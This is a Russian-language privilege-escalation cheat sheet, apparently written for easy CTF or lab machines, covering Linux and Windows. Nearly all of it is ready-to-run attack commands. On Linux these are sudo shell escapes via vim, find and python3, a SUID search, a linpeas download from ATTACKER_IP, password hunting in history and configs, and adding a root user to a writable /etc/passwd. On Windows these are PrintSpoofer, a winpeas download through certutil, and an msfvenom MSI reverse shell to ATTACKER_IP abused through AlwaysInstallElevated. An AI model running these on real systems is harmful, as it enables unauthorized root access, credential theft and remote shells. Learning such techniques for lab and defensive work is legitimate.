# Easy 05: Простая эскалация привилегий (Linux и Windows)

## Философия
На easy-уровне путь к root/SYSTEM обычно **один и очевидный**: одна разрешённая sudo-команда, один SUID-бинарник, одна незащищённая служба. Автоматический скрипт (linpeas/winpeas) практически всегда сразу подсвечивает решение.

---

## 1. Linux: sudo -l — первое, что нужно проверить

```bash
sudo -l
```
Если видишь разрешённую команду без пароля — сразу ищи её на **gtfobins.github.io**.

**Частые примеры на easy-машинах:**
```bash
# sudo -l показывает: (root) NOPASSWD: /usr/bin/vim
sudo vim -c ':!/bin/sh'

# (root) NOPASSWD: /usr/bin/find
sudo find . -exec /bin/sh \; -quit

# (root) NOPASSWD: /usr/bin/python3
sudo python3 -c 'import os; os.system("/bin/sh")'
```

---

## 2. Linux: SUID-бинарники

```bash
find / -perm -4000 -type f 2>/dev/null
```
Сравни результат со стандартным списком (`/usr/bin/passwd`, `/usr/bin/sudo` — норма). Всё нестандартное — проверяй на GTFOBins в разделе SUID.

---

## 3. Linux: автоматический скрипт как отправная точка

```bash
wget http://ATTACKER_IP:8000/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh
```
На easy-уровне обычно достаточно посмотреть на **жёлтые/красные** находки в начале вывода — это и есть путь.

---

## 4. Linux: пароли в файлах

```bash
cat ~/.bash_history
find / -name "*.bak" -o -name "*config*" 2>/dev/null
grep -ri "password" /var/www/html/*.php 2>/dev/null
```
Часто пароль от root лежит прямо в истории команд или конфиге приложения.

---

## 5. Linux: запись в /etc/passwd

```bash
ls -la /etc/passwd    # доступен на запись?
```
Если да:
```bash
openssl passwd -1 -salt xyz newpassword
echo 'hacker:$1$xyz$сгенерированный_хэш:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

---

## 6. Windows: whoami /priv

```powershell
whoami /priv
```
Если видишь `SeImpersonatePrivilege: Enabled` — используй готовый эксплойт из семейства Potato:
```powershell
PrintSpoofer.exe -i -c cmd
```

---

## 7. Windows: автоматический скрипт

```powershell
certutil -urlcache -f http://ATTACKER_IP:8000/winpeas.exe winpeas.exe
.\winpeas.exe
```
Смотри жёлтые/красные находки — обычно указывают прямо на службу с неверными правами или на сохранённые credentials.

---

## 8. Windows: AlwaysInstallElevated

```powershell
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
Если оба = 1:
```powershell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f msi -o payload.msi
msiexec /quiet /qn /i payload.msi
```

---

## 9. Windows: сохранённые пароли

```powershell
cmdkey /list
dir /s /b *pass* == *.config
findstr /si password *.txt *.ini *.xml
```

---

## Чек-лист "первые шаги после получения shell"
```
Linux:
1. sudo -l → GTFOBins
2. SUID-бинарники → GTFOBins
3. linpeas.sh
4. история команд, конфиги на пароли

Windows:
1. whoami /priv → Potato-эксплойты
2. winpeas.exe
3. AlwaysInstallElevated
4. cmdkey /list, поиск сохранённых паролей
```
